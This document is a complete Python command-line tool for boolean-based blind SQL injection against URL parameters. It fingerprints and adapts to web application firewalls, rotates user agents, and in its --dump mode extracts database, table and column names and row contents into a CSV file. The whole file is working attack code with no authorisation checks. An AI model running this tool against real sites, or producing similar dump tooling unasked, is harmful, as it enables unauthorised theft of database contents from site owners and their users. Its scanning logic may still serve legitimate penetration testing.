#!/usr/bin/env python3
import argparse
import csv
import sys
import time
import random
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import requests


WAF_FINGERPRINTS = {
    "Cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "server: cloudflare"],
        "body_keywords": ["cloudflare", "attention required", "captcha"],
        "status_codes": [403, 503]
    },
    "AWS WAF": {
        "headers": ["x-amzn-requestid", "x-amz-cf-id"],
        "body_keywords": ["aws waf", "request blocked"],
        "status_codes": [403]
    },
    "ModSecurity": {
        "headers": ["server: modsecurity", "x-modsecurity"],
        "body_keywords": ["modsecurity", "openresty", "406 not acceptable"],
        "status_codes": [403, 406]
    },
    "Imperva/Incapsula": {
        "headers": ["x-iinfo", "x-cdn", "server: incapsula"],
        "body_keywords": ["incapsula", "distil networks"],
        "status_codes": [403]
    },
    "Akamai": {
        "headers": ["x-akamai-transformed", "server: akamai"],
        "body_keywords": ["akamai", "access denied"],
        "status_codes": [403]
    },
    "F5 BIG-IP": {
        "headers": ["x-cnection", "x-wa-info", "server: big-ip"],
        "body_keywords": ["big-ip", "f5 networks"],
        "status_codes": [403]
    },
    "Barracuda": {
        "headers": ["server: barracuda"],
        "body_keywords": ["barracuda", "blocked by"],
        "status_codes": [403]
    },
    "Sucuri": {
        "headers": ["x-sucuri-id", "server: sucuri/cloudproxy"],
        "body_keywords": ["sucuri", "cloudproxy"],
        "status_codes": [403]
    },
    "Wordfence": {
        "headers": [],
        "body_keywords": ["wordfence", "blocked by wordfence"],
        "status_codes": [403, 503]
    }
}

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15"
]


class WAFDetector:
    def __init__(self):
        self.detected_waf = None
        self.waf_confidence = 0
        self.block_count = 0

    def detect(self, response):
        headers = {k.lower(): v.lower() for k, v in response.get("headers", {}).items()}
        body = response.get("text", "").lower()
        status = response.get("status_code", 0)

        for waf_name, fingerprints in WAF_FINGERPRINTS.items():
            score = 0

            for header_pattern in fingerprints["headers"]:
                if ":" in header_pattern:
                    h_name, h_value = header_pattern.split(":", 1)
                    h_name = h_name.strip().lower()
                    h_value = h_value.strip().lower()
                    if h_name in headers and h_value in headers[h_name]:
                        score += 3
                else:
                    if header_pattern.lower() in headers:
                        score += 2

            for keyword in fingerprints["body_keywords"]:
                if keyword.lower() in body:
                    score += 2

            if status in fingerprints["status_codes"]:
                score += 1

            if score >= 3:
                self.detected_waf = waf_name
                self.waf_confidence = min(100, score * 20)
                return True

        if status in [403, 406, 429, 503]:
            self.block_count += 1
            if self.block_count >= 2:
                self.detected_waf = "Unknown WAF"
                self.waf_confidence = 50
                return True

        return False

    def is_waf_blocked(self, response):
        status = response.get("status_code", 0)
        if status in [403, 406, 429, 503]:
            if self.detected_waf or self.block_count >= 1:
                return True
            if self.detect(response):
                return True
        return False

    def reset(self):
        self.block_count = 0


class RequestManager:
    def __init__(self, base_delay=1.0, timeout=10):
        self.base_delay = base_delay
        self.current_delay = base_delay
        self.timeout = timeout
        self.ua_index = 0
        self.waf_detector = WAFDetector()

    def get_headers(self):
        ua = USER_AGENTS[self.ua_index % len(USER_AGENTS)]
        self.ua_index += 1
        return {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1"
        }

    def send(self, url):
        time.sleep(self.current_delay)

        try:
            response = requests.get(
                url,
                headers=self.get_headers(),
                timeout=self.timeout,
                allow_redirects=True
            )
            result = {
                "status_code": response.status_code,
                "length": len(response.text),
                "text": response.text,
                "headers": dict(response.headers)
            }
        except requests.RequestException as e:
            result = {
                "status_code": 0,
                "length": 0,
                "text": "",
                "headers": {},
                "error": str(e)
            }

        if self.waf_detector.detect(result):
            print(f"    [!] WAF detected: {self.waf_detector.detected_waf} "
                  f"(confidence: {self.waf_detector.waf_confidence}%)")
            self.current_delay = min(self.current_delay * 2, 10.0)
            print(f"    [*] Adjusting request delay to {self.current_delay:.1f}s")

        return result

    def rotate_ua(self):
        self.ua_index += random.randint(1, len(USER_AGENTS) - 1)

    def get_waf_info(self):
        return {
            "detected": self.waf_detector.detected_waf is not None,
            "waf_name": self.waf_detector.detected_waf or "None",
            "confidence": self.waf_detector.waf_confidence,
            "current_delay": self.current_delay
        }


class BooleanBlindInjector:
    def __init__(self, base_url, param_name, param_value, request_manager, baseline_resp, payload_style="' AND 1=1 --"):
        self.base_url = base_url
        self.param_name = param_name
        self.param_value = param_value
        self.request_manager = request_manager
        self.baseline_resp = baseline_resp
        self.payload_style = payload_style
        self.true_length = None
        self.false_length = None
        self._calibrate()

    def _calibrate(self):
        url_true = build_url(self.base_url, self.param_name, self.param_value, "' AND 1=1 --")
        url_false = build_url(self.base_url, self.param_name, self.param_value, "' AND 1=2 --")
        resp_true = self.request_manager.send(url_true)
        resp_false = self.request_manager.send(url_false)
        self.true_length = resp_true["length"]
        self.false_length = resp_false["length"]

    def _is_true(self, condition):
        payload = f"' AND ({condition}) --"
        url = build_url(self.base_url, self.param_name, self.param_value, payload)
        resp = self.request_manager.send(url)
        if abs(resp["length"] - self.true_length) < abs(resp["length"] - self.false_length):
            return True
        return False

    def _get_length(self, query):
        for i in range(1, 100):
            condition = f"LENGTH(({query}))={i}"
            if self._is_true(condition):
                return i
        return 0

    def _extract_string(self, query, length=None):
        if length is None:
            length = self._get_length(query)
        if length == 0:
            return ""
        result = ""
        for i in range(1, length + 1):
            char = self._extract_char(query, i)
            if char is None:
                break
            result += char
            print(f"        [+] Extracted: {result}", end="\r")
        print()
        return result

    def _extract_char(self, query, position):
        low = 32
        high = 126
        while low <= high:
            mid = (low + high) // 2
            condition = f"ASCII(SUBSTRING(({query}),{position},1))>{mid}"
            if self._is_true(condition):
                low = mid + 1
            else:
                high = mid - 1
        if low == high or low == high + 1:
            return chr(low)
        return None

    def get_current_database(self):
        print(f"    [*] Extracting current database name...")
        return self._extract_string("SELECT DATABASE()")

    def get_table_count(self, db_name=None):
        if db_name:
            query = f"SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='{db_name}'"
        else:
            query = "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE()"
        for i in range(0, 200):
            condition = f"({query})={i}"
            if self._is_true(condition):
                return i
        return 0

    def get_tables(self, db_name=None, limit=10):
        tables = []
        count = self.get_table_count(db_name)
        print(f"    [*] Found {count} tables, extracting first {min(count, limit)}...")
        for i in range(min(count, limit)):
            if db_name:
                query = f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db_name}' LIMIT {i},1"
            else:
                query = f"SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT {i},1"
            table_name = self._extract_string(query)
            if table_name:
                tables.append(table_name)
                print(f"    [+] Table: {table_name}")
        return tables

    def get_column_count(self, table_name):
        query = f"SELECT COUNT(*) FROM information_schema.columns WHERE table_name='{table_name}'"
        for i in range(0, 100):
            condition = f"({query})={i}"
            if self._is_true(condition):
                return i
        return 0

    def get_columns(self, table_name):
        columns = []
        count = self.get_column_count(table_name)
        print(f"    [*] Found {count} columns in table '{table_name}'...")
        for i in range(count):
            query = f"SELECT column_name FROM information_schema.columns WHERE table_name='{table_name}' LIMIT {i},1"
            col_name = self._extract_string(query)
            if col_name:
                columns.append(col_name)
        return columns

    def get_row_count(self, table_name):
        query = f"SELECT COUNT(*) FROM {table_name}"
        for i in range(0, 10000):
            condition = f"({query})={i}"
            if self._is_true(condition):
                return i
        return 0

    def dump_rows(self, table_name, columns, limit=5):
        rows = []
        row_count = self.get_row_count(table_name)
        print(f"    [*] Table '{table_name}' has {row_count} rows, dumping first {min(row_count, limit)}...")
        for row_idx in range(min(row_count, limit)):
            row = {}
            for col in columns:
                query = f"SELECT {col} FROM {table_name} LIMIT {row_idx},1"
                value = self._extract_string(query)
                row[col] = value
            rows.append(row)
            print(f"    [+] Row {row_idx + 1}: {row}")
        return rows


def get_url_params(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    return params


def build_url(base_url, param_name, param_value, payload):
    parsed = urlparse(base_url)
    params = parse_qs(parsed.query)
    params[param_name] = [f"{param_value}{payload}"]
    new_query = urlencode({k: v[0] for k, v in params.items()})
    new_url = urlunparse((
        parsed.scheme,
        parsed.netloc,
        parsed.path,
        parsed.params,
        new_query,
        parsed.fragment
    ))
    return new_url


def compare_responses(resp1, resp2, request_manager, threshold=50):
    waf_info = request_manager.get_waf_info()

    if waf_info["detected"]:
        if request_manager.waf_detector.is_waf_blocked(resp1) or request_manager.waf_detector.is_waf_blocked(resp2):
            return False, "waf_blocked", waf_info

    len_diff = abs(resp1["length"] - resp2["length"])
    if len_diff > threshold:
        return True, "length", waf_info

    keywords = ["error", "warning", "mysql", "syntax", "sql", "ORA-", "PostgreSQL", "MariaDB", "Microsoft SQL Server"]
    text1_lower = resp1["text"].lower()
    text2_lower = resp2["text"].lower()

    for keyword in keywords:
        kw_lower = keyword.lower()
        in1 = kw_lower in text1_lower
        in2 = kw_lower in text2_lower
        if in1 != in2:
            return True, f"keyword:{keyword}", waf_info

    if resp1["status_code"] != resp2["status_code"]:
        if resp1["status_code"] in [403, 404, 500, 503] or resp2["status_code"] in [403, 404, 500, 503]:
            if waf_info["detected"] or resp1["status_code"] == 403 or resp2["status_code"] == 403:
                return False, "potential_waf_interference", waf_info
        return True, "status_code", waf_info

    return False, None, waf_info


def test_sql_injection(base_url, param_name, param_value, request_manager):
    payloads = [
        ("' AND 1=1 --", "' AND 1=2 --"),
        ("' OR 1=1 --", "' OR 1=2 --"),
        ("' AND '1'='1", "' AND '1'='2"),
        ("\" AND 1=1 --", "\" AND 1=2 --"),
    ]

    results = []

    for payload_true, payload_false in payloads:
        url_true = build_url(base_url, param_name, param_value, payload_true)
        url_false = build_url(base_url, param_name, param_value, payload_false)

        resp_true = request_manager.send(url_true)
        resp_false = request_manager.send(url_false)

        is_vulnerable, reason, waf_info = compare_responses(resp_true, resp_false, request_manager)

        results.append({
            "param": param_name,
            "payload_true": payload_true,
            "payload_false": payload_false,
            "url_true": url_true,
            "url_false": url_false,
            "len_true": resp_true["length"],
            "len_false": resp_false["length"],
            "status_true": resp_true["status_code"],
            "status_false": resp_false["status_code"],
            "vulnerable": is_vulnerable,
            "reason": reason or "",
            "waf_detected": waf_info["detected"],
            "waf_name": waf_info["waf_name"],
            "waf_confidence": waf_info["confidence"]
        })

    return results


def perform_data_dump(base_url, param_name, param_value, request_manager, baseline_resp, output_file):
    print(f"\n{'='*60}")
    print(f"[*] Starting data dump on parameter: {param_name}")
    print(f"{'='*60}")

    injector = BooleanBlindInjector(
        base_url, param_name, param_value, request_manager, baseline_resp
    )

    dump_data = {
        "database": "",
        "tables": [],
        "dumped_tables": []
    }

    try:
        db_name = injector.get_current_database()
        print(f"\n[+] Current database: {db_name}")
        dump_data["database"] = db_name

        tables = injector.get_tables(db_name, limit=10)
        dump_data["tables"] = tables

        for table_name in tables[:3]:
            print(f"\n[*] Dumping table: {table_name}")
            columns = injector.get_columns(table_name)
            print(f"    [+] Columns: {', '.join(columns)}")
            rows = injector.dump_rows(table_name, columns, limit=5)
            dump_data["dumped_tables"].append({
                "table_name": table_name,
                "columns": columns,
                "rows": rows
            })

        dump_output = output_file.replace(".csv", "_dump.csv")
        write_dump_report(dump_data, dump_output)
        print(f"\n[+] Data dump complete! Report saved to: {dump_output}")

    except Exception as e:
        print(f"[!] Data dump failed: {str(e)}")
        import traceback
        traceback.print_exc()

    return dump_data


def write_dump_report(dump_data, output_file):
    with open(output_file, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["Database", dump_data["database"]])
        writer.writerow([])
        writer.writerow(["Tables Found"] + dump_data["tables"])
        writer.writerow([])

        for table_data in dump_data["dumped_tables"]:
            writer.writerow([f"Table: {table_data['table_name']}"])
            writer.writerow(table_data["columns"])
            for row in table_data["rows"]:
                writer.writerow([row.get(col, "") for col in table_data["columns"]])
            writer.writerow([])


def main():
    parser = argparse.ArgumentParser(
        description="SQL Injection Vulnerability Scanner (Boolean-based Blind with WAF Detection and Data Dump)"
    )
    parser.add_argument(
        "url",
        help="Target URL with parameters (e.g., http://example.com/page?id=1)"
    )
    parser.add_argument(
        "-o", "--output",
        default="sql_injection_report.csv",
        help="Output CSV report file (default: sql_injection_report.csv)"
    )
    parser.add_argument(
        "-t", "--threshold",
        type=int,
        default=50,
        help="Length difference threshold (default: 50)"
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=10,
        help="Request timeout in seconds (default: 10)"
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=1.0,
        help="Base delay between requests in seconds (default: 1.0)"
    )
    parser.add_argument(
        "--dump",
        action="store_true",
        help="Enable data dump if injection point is confirmed"
    )

    args = parser.parse_args()

    print(f"[*] Scanning URL: {args.url}")
    print(f"[*] Output file: {args.output}")
    if args.dump:
        print(f"[*] Data dump enabled")

    params = get_url_params(args.url)

    if not params:
        print("[!] No URL parameters found. Please provide a URL with query parameters.")
        sys.exit(1)

    print(f"[*] Found {len(params)} parameter(s): {', '.join(params.keys())}")

    request_manager = RequestManager(base_delay=args.delay, timeout=args.timeout)

    print("[*] Sending baseline request for WAF detection...")
    baseline_resp = request_manager.send(args.url)
    waf_info = request_manager.get_waf_info()
    if waf_info["detected"]:
        print(f"[!] WAF detected during baseline: {waf_info['waf_name']} "
              f"(confidence: {waf_info['confidence']}%)")
    else:
        print("[*] No WAF detected during baseline check")

    all_results = []
    vulnerable_params = []

    for param_name, param_values in params.items():
        param_value = param_values[0] if param_values else ""
        print(f"[*] Testing parameter: {param_name}")

        results = test_sql_injection(args.url, param_name, param_value, request_manager)
        all_results.extend(results)

        vuln_count = sum(1 for r in results if r["vulnerable"])
        if vuln_count >= 2:
            vulnerable_params.append((param_name, param_value))

        for result in results:
            if result["vulnerable"]:
                print(f"    [!] POTENTIAL VULNERABILITY: {param_name} "
                      f"(diff: {abs(result['len_true'] - result['len_false'])}, "
                      f"reason: {result['reason']})")
            elif result["reason"] == "waf_blocked":
                print(f"    [i] Test blocked by WAF: {param_name} "
                      f"(WAF: {result['waf_name']})")
            elif result["reason"] == "potential_waf_interference":
                print(f"    [i] Potential WAF interference: {param_name} "
                      f"(results may be unreliable)")

    csv_fields = [
        "param", "payload_true", "payload_false", "url_true", "url_false",
        "len_true", "len_false", "status_true", "status_false", "vulnerable",
        "reason", "waf_detected", "waf_name", "waf_confidence"
    ]

    with open(args.output, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=csv_fields)
        writer.writeheader()
        writer.writerows(all_results)

    vulnerable_count = sum(1 for r in all_results if r["vulnerable"])
    waf_blocked_count = sum(1 for r in all_results if r["reason"] == "waf_blocked")
    waf_interference_count = sum(1 for r in all_results if r["reason"] == "potential_waf_interference")

    print(f"\n[+] Scan complete!")
    print(f"[+] Total tests: {len(all_results)}")
    print(f"[+] Potential vulnerabilities found: {vulnerable_count}")
    if waf_info["detected"]:
        print(f"[!] WAF detected: {waf_info['waf_name']} (confidence: {waf_info['confidence']}%)")
    if waf_blocked_count > 0:
        print(f"[!] Tests blocked by WAF: {waf_blocked_count}")
    if waf_interference_count > 0:
        print(f"[!] Tests with potential WAF interference: {waf_interference_count}")
    print(f"[+] Report saved to: {args.output}")

    if args.dump and vulnerable_params:
        print(f"\n[*] Found {len(vulnerable_params)} vulnerable parameter(s) for data dump")
        for param_name, param_value in vulnerable_params:
            perform_data_dump(args.url, param_name, param_value, request_manager, baseline_resp, args.output)
    elif args.dump:
        print("\n[!] No vulnerable parameters confirmed, skipping data dump")


if __name__ == "__main__":
    main()
